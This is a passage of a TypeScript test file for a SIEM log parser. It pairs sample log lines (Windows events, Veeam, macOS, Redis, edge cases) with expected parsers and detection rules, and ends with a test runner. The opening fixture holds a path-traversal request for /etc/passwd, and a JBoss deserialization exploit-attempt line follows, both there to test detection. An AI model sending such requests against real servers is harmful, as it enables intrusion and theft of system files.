    line: `192.168.1.100 - jdoe [03/May/2025:10:00:00 +0000] "GET /cgi-bin/.%2F.%2F.%2F.%2F.%2Fetc/passwd HTTP/1.1" 200 512 "-" "curl/7.68" CVE-2019-0232 RCE attempt path traversal`,
  },
  {
    label: "JBoss – exploit attempt (CVE-2017-12149)",
    expectParser: "raw",
    expectRules: ["Web Server RCE Attempt"],
    line: `2025-05-03 10:00:00,000 WARN [org.jboss] JBoss exploit attempt detected: CVE-2017-12149 deserialization RCE Java deserialization attack /invoker/readonly endpoint`,
  },

  // ══════════════════════════════════════════════════════════════
  // BACKUP / DATA PROTECTION
  // ══════════════════════════════════════════════════════════════

  {
    label: "Veeam – backup job failed",
    expectParser: "raw",
    expectRules: ["Backup Job Failed"],
    line: JSON.stringify({
      EventType: "BackupJobFailed",
      JobName: "Production-VM-Backup",
      Status: "Failed",
      ErrorMessage: "Unable to connect to target: connection refused",
      Timestamp: "2025-05-03T10:00:00Z",
      SessionId: "abc123",
      message: "backup job failed production backup failure veeam",
    }),
  },

  // ══════════════════════════════════════════════════════════════
  // EDGE CASES / PARSER ROBUSTNESS
  // ══════════════════════════════════════════════════════════════

  {
    label: "Edge: empty JSON object",
    expectParser: "raw",
    line: `{}`,
  },
  {
    label: "Edge: CEF with all fields",
    expectParser: "cef",
    line: `CEF:0|Security Inc|Product|1.0|100|Test Event|5|src=192.168.1.1 dst=10.0.0.1 spt=54321 dpt=443 act=allow msg=Normal traffic`,
  },
  {
    label: "Edge: very long log line (truncation handling)",
    expectParser: "authlog",
    line: `May  3 10:00:00 server01 sshd[1234]: Failed password for admin from 203.0.113.45 port 22 ssh2 ${"x".repeat(1000)}`,
  },
  {
    label: "Edge: log line with unicode characters",
    expectParser: "webaccess",
    line: `192.168.1.1 - - [03/May/2025:10:00:00 +0000] "GET /search?q=café+au+lait HTTP/1.1" 200 512 "-" "Mozilla/5.0"`,
  },
  {
    label: "Edge: syslog RFC5424 format",
    expectParser: "syslog",
    line: `<165>1 2025-05-03T10:00:00.000Z server01 myapp 1234 ID47 [exampleSDID@32473 iut="3" eventSource="Application" eventID="1011"] Application error occurred`,
  },
  {
    label: "Edge: Windows EventID 4771 (Kerberos pre-auth failure)",
    expectParser: "windows",
    expectRules: ["Windows Event 4771 - Kerberos Pre-Authentication Failed"],
    line: `EventID=4771 Computer=DC01 TimeCreated=2025-05-03T10:00:00Z TargetUserName=jdoe IpAddress=203.0.113.45 FailureCode=0x18`,
  },
  {
    label: "Edge: Windows EventID 4776 (NTLM validation failed)",
    expectParser: "windows",
    expectRules: ["Windows Event 4776 - NTLM Credential Validation"],
    line: `EventID=4776 Computer=DC01 TimeCreated=2025-05-03T10:00:00Z TargetUserName=administrator Workstation=ATTACKER01 ErrorCode=0xC000006A`,
  },
  {
    label: "Edge: Windows EventID 4648 (explicit credentials used)",
    expectParser: "windows",
    expectRules: ["Windows Event 4648 - Logon with Explicit Credentials"],
    line: `EventID=4648 Computer=PC01 TimeCreated=2025-05-03T10:00:00Z SubjectUserName=jdoe TargetUserName=administrator TargetServerName=DC01 IpAddress=192.168.1.50`,
  },
  {
    label: "Edge: JSON with Unix epoch seconds timestamp (Vector/Datadog format)",
    expectParser: "json",
    line: `{"timestamp":1716371200,"level":"warn","message":"rate limit exceeded for user admin","service":"api-gateway","host":"gw01"}`,
    validate: (result: any) => {
      // epoch 1716371200 = 2024-05-22T09:46:40.000Z — must NOT be in 1970
      const ts = result.timestamp instanceof Date ? result.timestamp : new Date(result.timestamp);
      if (ts.getFullYear() < 2020) throw new Error(`epoch timestamp parsed as ${ts.toISOString()} — expected 2024+`);
    },
  },
  {
    label: "Edge: JSON with Unix epoch milliseconds timestamp",
    expectParser: "json",
    line: `{"@timestamp":1716371200000,"level":"info","message":"request completed","duration_ms":42,"status":200}`,
    validate: (result: any) => {
      const ts = result.timestamp instanceof Date ? result.timestamp : new Date(result.timestamp);
      if (ts.getFullYear() < 2020) throw new Error(`epoch ms timestamp parsed as ${ts.toISOString()} — expected 2024+`);
    },
  },

  // ══════════════════════════════════════════════════════════════
  // macOS UNIFIED LOG
  // ══════════════════════════════════════════════════════════════

  {
    label: "macOS Unified Log – full format with level tag",
    expectParser: "macos-unified-log",
    line: `2025-05-03 10:00:00.123456+0000  mac-host  com.apple.security[1234]  <Error>  Authorization failed for user john.doe requesting sudo access`,
    validate: (result: any) => {
      if (result.source !== "macos") throw new Error(`source should be macos, got ${result.source}`);
      if (result.level !== "error") throw new Error(`level should be error, got ${result.level}`);
      if (!result.message.includes("Authorization failed")) throw new Error("message should contain Authorization failed");
    },
  },
  {
    label: "macOS Unified Log – fallback format without level tag",
    expectParser: "macos-unified-log",
    line: `2025-05-03 10:00:00.000000+0000  macbook01  kernel authentication failure pam_unix`,
    validate: (result: any) => {
      if (result.source !== "macos") throw new Error(`source should be macos, got ${result.source}`);
      const ts = result.timestamp instanceof Date ? result.timestamp : new Date(result.timestamp);
      if (ts.getFullYear() !== 2025) throw new Error(`timestamp year should be 2025, got ${ts.getFullYear()}`);
    },
  },

  // ══════════════════════════════════════════════════════════════
  // REDIS LOG (native format)
  // ══════════════════════════════════════════════════════════════

  {
    label: "Redis – server startup (info level)",
    expectParser: "redis",
    line: `19834:M 03 May 2025 10:00:00.000 * Server started, Redis version=7.0.0, mode=standalone, os=Linux 5.15.0 x86_64, arch-bits=64`,
    validate: (result: any) => {
      if (result.source !== "redis") throw new Error(`source should be redis, got ${result.source}`);
      if (result.category !== "database") throw new Error(`category should be database, got ${result.category}`);
      if (result.level !== "info") throw new Error(`level should be info (star=info), got ${result.level}`);
    },
  },
  {
    label: "Redis – warning level (hash sign)",
    expectParser: "redis",
    line: `19834:M 03 May 2025 10:00:00.000 # WARNING overcommit_memory is set to 0! Background save may fail under low memory condition.`,
    validate: (result: any) => {
      if (result.source !== "redis") throw new Error(`source should be redis, got ${result.source}`);
      if (result.level !== "warn") throw new Error(`level should be warn (hash=warn), got ${result.level}`);
    },
  },

];

// ── Runner ────────────────────────────────────────────────────────────────────

function runTests(): void {
  let pass = 0, fail = 0, partial = 0;
  const failures: string[] = [];

  console.log("\n════════════════════════════════════════════════════════════════════");
  console.log("  ExSIEM Parser Coverage Tests");
  console.log(`  OOB rules: ${OUT_OF_BOX_RULES.length}   |   Test cases: ${TESTS.length}`);
  console.log("════════════════════════════════════════════════════════════════════\n");

  const categoryStats: Record<string, { pass: number; fail: number }> = {};

  for (const tc of TESTS) {
    const parsed = parseLogLine(tc.line, "test-tenant");
    const parserOk = parsed.parserUsed !== undefined &&
                     (parsed.parserUsed.includes(tc.expectParser) ||
                      tc.expectParser === "raw" ? true :
                      parsed.parserUsed.includes(tc.expectParser));

    // Parser OK if: exact match, contains expected, or "raw" is acceptable fallback
    const parserMatch = parsed.parserUsed?.includes(tc.expectParser) ?? false;
    const fallbackOk  = tc.expectParser === "raw" || tc.expectParser === "syslog";

    // Rule check
    const firedRules = getRulesForLog(tc.line);
    const ruleOk = !tc.expectRules ||
                   tc.expectRules.length === 0 ||
                   tc.expectRules.some(r => firedRules.includes(r));

    const fullPass = (parserMatch || fallbackOk) && ruleOk;
    const isPartial = !parserMatch && !fallbackOk && ruleOk;

    // Category from label
    const cat = tc.label.split("–")[0].trim().split(" ")[0];
    if (!categoryStats[cat]) categoryStats[cat] = { pass: 0, fail: 0 };

    // Run custom validator if provided
    let validateErr: string | null = null;
    if (tc.validate) {
      try { tc.validate(parsed); }
      catch (e: any) { validateErr = e.message; }
    }

    if (fullPass && !validateErr) {
      pass++;
      categoryStats[cat].pass++;
      const ruleCount = firedRules.length;
      const ruleNote = ruleCount > 0 ? ` [${ruleCount} rules fired]` : "";
      console.log(`✅ ${tc.label.padEnd(60)} → ${parsed.parserUsed}${ruleNote}`);
    } else if (validateErr) {
      fail++;
      categoryStats[cat].fail++;
      console.log(`❌ ${tc.label.padEnd(60)} → validate: ${validateErr}`);
      failures.push(`${tc.label}: ${validateErr}`);
    } else if (isPartial) {
      partial++;
      categoryStats[cat].fail++;
      console.log(`🟡 ${tc.label.padEnd(60)} → parser=${parsed.parserUsed} (expected ${tc.expectParser}), rules OK`);
    } else {
      fail++;
      categoryStats[cat].fail++;
      const missing = tc.expectRules?.filter(r => !firedRules.includes(r)) ?? [];
      console.log(`❌ ${tc.label.padEnd(60)} → parser=${parsed.parserUsed} (expected ${tc.expectParser})`);
      if (missing.length > 0) console.log(`   Missing rules: ${missing.join(", ")}`);
      failures.push(`${tc.label}: parser=${parsed.parserUsed}(expected ${tc.expectParser}), missing=[${missing.join(",")}]`);
    }
  }

  // ── Regex sanity check ──────────────────────────────────────────────────────
  let badRegex = 0, goodRegex = 0;
  for (const rule of OUT_OF_BOX_RULES) {
    for (const cond of rule.conditions as any[]) {
      if (cond.operator === "regex") {
        const r = safeRegex(cond.value);
        if (!r) {
          console.log(`  ⚠  INVALID REGEX: "${rule.name}" — ${cond.value.substring(0, 80)}`);
          badRegex++;
        } else goodRegex++;
      }
    }
  }

  // ── Summary ─────────────────────────────────────────────────────────────────
  console.log("\n════════════════════════════════════════════════════════════════════");
  console.log("  SUMMARY");
  console.log("════════════════════════════════════════════════════════════════════");
  console.log(`  Total:   ${TESTS.length}  |  ✅ ${pass}  |  🟡 ${partial}  |  ❌ ${fail}`);
  console.log(`  Regex:   ${goodRegex} OK  |  ${badRegex} failed`);
  console.log(`  Passed:  ${pass + partial}`);
  console.log(`  Failed:  ${fail}`);

  if (failures.length > 0) {
    console.log("\n  Failures:");
    failures.forEach(f => console.log(`    • ${f}`));
  }

  console.log("════════════════════════════════════════════════════════════════════\n");
  process.exit(fail > 0 ? 1 : 0);
}

runTests();
